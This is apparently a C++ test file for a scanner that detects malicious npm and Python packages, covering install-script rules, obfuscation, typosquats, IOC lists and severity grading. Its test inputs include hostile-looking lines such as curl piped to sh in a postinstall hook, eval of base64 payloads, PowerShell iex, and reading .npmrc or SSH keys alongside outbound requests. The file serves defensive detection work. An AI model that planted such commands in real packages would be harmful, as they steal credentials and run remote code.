// Malicious / obfuscated package scanner rules (PLAN.md section 10). Every string here is
// inert synthetic text: it looks like the pattern a rule checks for, decodes (at most) to a
// harmless marker, and is never executed, required or fetched.
#include "core/package_rules.hpp"

#include <algorithm>
#include <iostream>
#include <string>

using namespace zeroday::pkg;

namespace {
int failures = 0;
int checks = 0;
void check(bool condition, const std::string& name) {
    ++checks;
    if (!condition) { std::cerr << "FAIL: " << name << "\n"; ++failures; }
}

bool has_rule(const std::vector<Signal>& signals, std::string_view rule) {
    return std::any_of(signals.begin(), signals.end(), [&](const Signal& s) { return s.rule == rule; });
}

// Deterministic pseudo-random text over the base64 alphabet (high entropy, decodes to noise).
std::string noise(std::size_t length) {
    static const char alphabet[] = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    std::string out;
    unsigned state = 12345U;
    for (std::size_t i = 0; i < length; ++i) {
        state = state * 1103515245U + 12345U;
        out.push_back(alphabet[(state >> 16) % 64U]);
    }
    return out;
}

// A minified-looking bundle: no long encoded literals, no exec sinks.
std::string benign_bundle() {
    std::string out;
    for (int i = 0; i < 400; ++i)
        out += "var a" + std::to_string(i) + "=function(b,c){return b+c*" + std::to_string(i) + "};exports.f" + std::to_string(i) + "=a" + std::to_string(i) + ";";
    return out;
}
} // namespace

int main() {
    // package.json ------------------------------------------------------------------------------
    {
        const auto m = parse_package_json("\xEF\xBB\xBF{\"name\":\"demo-pkg\",\"version\":\"1.2.3\",\"scripts\":{\"test\":\"jest\",\"postinstall\":\"node setup.js\","
                                          "\"preinstall\":\"echo \\\"hi\\\"\"},\"dependencies\":{\"a\":[1,2,{\"b\":null}]}}");
        check(m.valid && m.name == "demo-pkg" && m.version == "1.2.3", "Manifest name and version");
        check(m.install_scripts.size() == 2 && m.install_scripts[0].first == "postinstall", "Only install-time scripts are kept");
        check(m.install_scripts[1].second == "echo \"hi\"", "Escaped quotes are decoded");
        check(!parse_package_json("{\"name\":\"x\"").valid, "Truncated manifest is not valid");
        check(!parse_package_json("not json").valid, "Non-JSON is not valid");
        check(parse_package_json("{}").valid, "Empty object is valid");
    }
    // Install commands --------------------------------------------------------------------------
    {
        check(scan_install_command("postinstall", "node-gyp rebuild", "package.json").empty(), "node-gyp is not flagged");
        check(scan_install_command("postinstall", "node scripts/setup.js", "package.json").empty(), "A plain script run is not flagged");
        check(scan_install_command("install", "echo pliex tools", "package.json").empty(), "Token boundaries: pliex is not iex");
        const auto curl = scan_install_command("postinstall", "curl -s http://192.0.2.1/x | sh", "package.json");
        check(has_rule(curl, rule::install_exec) && curl.front().strength == Strength::strong, "curl piped to a shell is strong");
        check(has_rule(scan_install_command("preinstall", "node -e \"console.log(1)\"", "package.json"), rule::install_exec), "node -e is strong");
        check(has_rule(scan_install_command("postinstall", "powershell -enc AAAA", "package.json"), rule::install_exec), "powershell -enc is strong");
        const auto shell = scan_install_command("postinstall", "sh -c \"make\"", "package.json");
        check(has_rule(shell, rule::install_shell) && shell.front().strength == Strength::medium, "sh -c alone is medium");
        check(has_rule(scan_install_command("postinstall", "curl http://192.0.2.1/a.exe -o a.exe", "package.json"), rule::native_drop), "Executable plus download is a native drop");
        check(install_script_target("node scripts/setup.js") == std::optional<std::string>("scripts/setup.js"), "Install target of node <file>");
        check(install_script_target("./run.sh") == std::optional<std::string>("run.sh"), "Install target of a bare script");
        check(!install_script_target("node ../outside.js").has_value(), "Targets outside the package are refused");
        check(!install_script_target("node-gyp rebuild").has_value(), "No target for node-gyp");
    }
    // Decode then execute -----------------------------------------------------------------------
    {
        const auto js = scan_text("lib/a.js", "var x = eval(atob('WkVST0RBWS1JTkVSVC1NQVJLRVI='));", false);
        check(has_rule(js, rule::decode_exec) && js.front().strength == Strength::strong, "eval of atob is strong");
        check(has_rule(scan_text("a.js", "new Function(Buffer.from('QUJD', 'base64').toString())", false), rule::decode_exec), "Function from Buffer base64");
        check(has_rule(scan_text("a.js", "vm.runInNewContext(String.fromCharCode(90,69))", false), rule::decode_exec), "vm.runIn* with fromCharCode");
        check(!has_rule(scan_text("a.js", "var v = eval('1+1');", false), rule::decode_exec), "eval without a decoder is not flagged");
        const std::string far = "eval(x);" + std::string(600, ' ') + "atob('QUJD');";
        check(!has_rule(scan_text("a.js", far, false), rule::decode_exec), "A decoder far from the sink is not paired");
        check(!has_rule(scan_text("a.js", "function(a){return a}; var f = function(b){};", false), rule::decode_exec), "Anonymous functions are not Function()");
        check(has_rule(scan_text("setup.py", "exec(base64.b64decode('QUJD'))", true), rule::decode_exec), "Python exec of b64decode");
        check(!has_rule(scan_text("db.py", "cursor.execute('select 1')", false), rule::decode_exec), "cursor.execute is not exec(");
        check(has_rule(scan_text("x.ps1", "iex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('QUJD')))", false), rule::decode_exec), "PowerShell iex with FromBase64String");
        check(scan_text("a.png", "eval(atob('x'))", false).empty(), "Unsupported file kinds are not read as code");
    }
    // Bounded, display-only decoding --------------------------------------------------------------
    {
        const auto b64 = decode_preview("WkVST0RBWS1JTkVSVC1NQVJLRVI=");
        check(b64.find("ZERODAY-INERT-MARKER") != std::string::npos, "Base64 decodes in memory to the inert marker");
        check(decode_preview("5a45524f4441592d494e4552542d4d41524b4552").find("ZERODAY-INERT-MARKER") != std::string::npos, "Hex decodes to the inert marker");
        const auto layered = decode_preview("V2tWU1QwUkJXUzFKVGtWU1ZDMU5RVkpMUlZJPQ==");
        check(layered.find("two layers") != std::string::npos && layered.find("ZERODAY-INERT-MARKER") != std::string::npos, "Two layers are decoded, no more");
        check(decode_preview("TVoCAwQFBgcICQoLDA0ODxAREhMUFRYXGBkaGxwdHh8gISIjJCUmJygpKissLS4vMDEyMzQ1Njc4OTo7").find("Windows executable") != std::string::npos,
              "Binary output is described, not shown");
        check(decode_preview("short").empty() && decode_preview("not base64 !!!!!!!!").empty(), "Undecodable text gives no preview");
        const auto bounded = decode_preview(std::string(100000, 'A'));
        check(bounded.size() < 400, "Preview output is bounded");
    }
    // Obfuscation -----------------------------------------------------------------------------------
    {
        std::string ids;
        for (int i = 0; i < 40; ++i) ids += "var _0x" + std::string(i % 2 ? "1a2b" : "3c4d5e") + " = " + std::to_string(i) + ";";
        const auto hex = scan_text("o.js", ids, false);
        check(has_rule(hex, rule::hex_identifiers) && hex.front().strength == Strength::weak, "_0x identifiers are weak");
        check(!has_rule(scan_text("o.js", "var _0x1a2b = 1; var _0x1a2c = 2;", false), rule::hex_identifiers), "A few _0x names are not enough");

        const auto literal = "var blob = '" + noise(2500) + "';";
        const auto encoded = scan_text("b.js", literal, false);
        check(has_rule(encoded, rule::encoded_literal) && encoded.front().strength == Strength::weak, "A long high-entropy literal is weak");
        check(!has_rule(scan_text("b.js", "var f = 'data:image/png;base64," + noise(2500) + "';", false), rule::encoded_literal), "Embedded images are not flagged");
        check(!has_rule(scan_text("b.js", "//# sourceMappingURL=data:application/json;base64," + noise(2500), false), rule::encoded_literal), "Inline source maps are not flagged");
        check(!has_rule(scan_text("b.js", "var s = '" + std::string(3000, 'a') + "';", false), rule::encoded_literal), "Low-entropy runs are not flagged");

        const auto bundle = scan_text("dist/app.min.js", benign_bundle(), false);
        check(bundle.empty(), "A benign minified bundle has no signals");
        check(assess(bundle, false).severity == Severity::none, "A benign bundle is not even low");
        const auto weak_only = assess(hex, false);
        check(weak_only.severity == Severity::low && weak_only.verdict == Verdict::needs_review, "Obfuscation alone is low needs_review");
        check(!flows_to_findings(weak_only), "Weak signals alone do not create findings");
    }
    // Sensitive access plus egress, native drop, .pth ------------------------------------------------
    {
        const auto both = scan_text("steal.js", "const p = os.homedir() + '/.npmrc'; https.request('https://example.invalid/x');", false);
        check(has_rule(both, rule::sensitive_egress) && both.front().strength == Strength::strong, "Credential path plus egress is strong");
        check(!has_rule(scan_text("rc.js", "const p = os.homedir() + '/.npmrc';", false), rule::sensitive_egress), "Reading .npmrc alone is not flagged");
        check(!has_rule(scan_text("net.js", "https.request('https://example.invalid/x');", false), rule::sensitive_egress), "Network use alone is not flagged");
        check(has_rule(scan_text("ip.js", "const t = '.ssh/id_rsa'; fetchIt('http://203.0.113.7/up');", false), rule::sensitive_egress), "A raw IP URL counts as egress");
        check(has_rule(scan_text("dl.js", "const u = 'https://example.invalid/a.exe'; fs.writeFile('a.exe', data);", true), rule::native_drop), "Install-time executable download");
        check(!has_rule(scan_text("dl.js", "const u = 'https://example.invalid/a.exe'; fs.writeFile('a.exe', data);", false), rule::native_drop), "Not install-time: no native drop rule");
        check(has_rule(scan_text("evil.pth", "import os\nimport base64, sys; exec(base64.b64decode('QUJD'))\n", false), rule::pth_exec), ".pth import line that executes");
        check(!has_rule(scan_text("ok.pth", "import os\n/usr/lib/python\n", false), rule::pth_exec), "A plain .pth import is not flagged");
    }
    // Names -----------------------------------------------------------------------------------------
    {
        check(edit_distance("lodash", "lodahs") == 1, "Transposition is one edit");
        check(edit_distance("kitten", "sitting") == 3, "Edit distance basics");
        check(typosquat_of(Ecosystem::npm, "lodahs") == std::optional<std::string>("lodash"), "lodahs is near lodash");
        check(typosquat_of(Ecosystem::npm, "expresss") == std::optional<std::string>("express"), "expresss is near express");
        check(!typosquat_of(Ecosystem::npm, "lodash").has_value(), "The popular package itself is not a typosquat");
        check(!typosquat_of(Ecosystem::npm, "preact").has_value(), "A known legitimate neighbour is not flagged");
        check(!typosquat_of(Ecosystem::npm, "@babel/lodahs").has_value(), "Scoped names are not compared");
        check(!typosquat_of(Ecosystem::npm, "ab").has_value(), "Very short names are not compared");
        check(!typosquat_of(Ecosystem::npm, "completely-different-name").has_value(), "Unrelated names are not flagged");
        check(typosquat_of(Ecosystem::python, "Reqeusts") == std::optional<std::string>("requests"), "Python names are normalised and compared");
        check(!typosquat_of(Ecosystem::editor_extension, "lodahs").has_value(), "Editor extensions have no popular list");
        check(popular_name_count() > 100, "A bundled popular-name list exists");
    }
    // Offline IOC list ---------------------------------------------------------------------------------
    {
        const auto list = parse_ioc_list("# as-of: 2026-11-10\r\n# source: synthetic\r\n# license: CC0-1.0\r\n# synthetic: true\r\n\r\n"
                                         "npm|Evil-Pkg|1.0.0|ref-1|note one\r\nnpm|any-version|*|ref-2\r\npython|Evil_Py|0.0.1|ref-3|n\r\neditor|pub.ext|*|ref-4|n\r\n");
        check(list.error.empty() && list.entries.size() == 4, "IOC list parses");
        check(list.as_of == "2026-11-10" && list.source == "synthetic" && list.license == "CC0-1.0" && list.synthetic, "IOC list carries provenance");
        const auto* hit = list.match(Ecosystem::npm, "evil-pkg", "1.0.0");
        check(hit && hit->reference == "ref-1", "Exact name and version match, case-insensitively");
        check(!list.match(Ecosystem::npm, "evil-pkg", "1.0.1"), "A different version does not match");
        check(list.match(Ecosystem::npm, "any-version", "9.9.9") != nullptr, "A * entry matches every version");
        check(list.match(Ecosystem::python, "evil-py", "0.0.1") != nullptr, "Python names are normalised");
        check(!list.match(Ecosystem::npm, "evil-py", "0.0.1"), "Ecosystems are separate");
        check(list.match(Ecosystem::editor_extension, "pub.ext", "3.0.0") != nullptr, "Editor extension entry");
        check(!parse_ioc_list("npm|only-two").error.empty(), "A malformed line is an error");
        check(!parse_ioc_list("ruby|x|1|r|n").error.empty(), "An unknown ecosystem is an error");
        check(parse_ioc_list("npm|x|1|r|n").synthetic, "A list without a synthetic header is treated as test data");
        check(!parse_ioc_list("# synthetic: false\nnpm|x|1|r|n").synthetic, "synthetic: false is honoured");
    }
    // Classification ------------------------------------------------------------------------------------
    {
        const auto ioc = assess({}, true);
        check(ioc.verdict == Verdict::known_malicious && ioc.severity == Severity::high && ioc.rule == rule::ioc, "Only an IOC match is high known_malicious");
        const auto strong = assess(scan_install_command("postinstall", "curl http://192.0.2.1/x | sh", "package.json"), false);
        check(strong.verdict == Verdict::needs_review && strong.severity == Severity::medium && flows_to_findings(strong), "A strong signal is medium needs_review");
        auto many = scan_install_command("postinstall", "curl http://192.0.2.1/x | sh", "package.json");
        const auto more = scan_text("a.js", "eval(atob('QUJD')); const k = '.npmrc'; https.get('http://203.0.113.7/');", false);
        many.insert(many.end(), more.begin(), more.end());
        const auto combo = assess(many, false);
        check(combo.strong >= 3 && combo.severity == Severity::medium && combo.verdict == Verdict::needs_review, "Several strong signals still never exceed medium without an IOC");
        check(combo.summary.find("known malicious") == std::string::npos && combo.summary.find("not prove") != std::string::npos, "Heuristic text never calls a package malicious");
        const auto medium = assess(scan_install_command("postinstall", "sh -c make", "package.json"), false);
        check(medium.severity == Severity::medium, "A medium signal is medium");
        check(assess({}, false).severity == Severity::none && assess({}, false).verdict == Verdict::none, "No signals, no verdict");
        check(!rule_description(rule::decode_exec).empty() && rule_description("nope").empty(), "Every rule has a description");
    }
    // Text helpers ----------------------------------------------------------------------------------------
    {
        check(shannon_entropy("aaaa") == 0.0 && shannon_entropy("abcd") > 1.9, "Entropy basics");
        const auto excerpt = excerpt_of(std::string("a\nb\tc\x01\xFF") + std::string(300, 'x'), 0, 400, 20);
        check(excerpt.size() <= 24 && excerpt.find('\n') == std::string::npos && excerpt.find('\x01') == std::string::npos, "Excerpts are printable and bounded");
        check(classify_file("index.mjs") == FileKind::javascript && classify_file("types.d.ts") == FileKind::other && classify_file("a.js.map") == FileKind::other, "File kinds");
        check(classify_file("PACKAGE.JSON") == FileKind::manifest && is_scannable("setup.py") && !is_scannable("logo.png"), "Scannable files");
    }
    std::cout << checks << " package rule assertions; " << failures << " failures.\n";
    return failures ? 1 : 0;
}
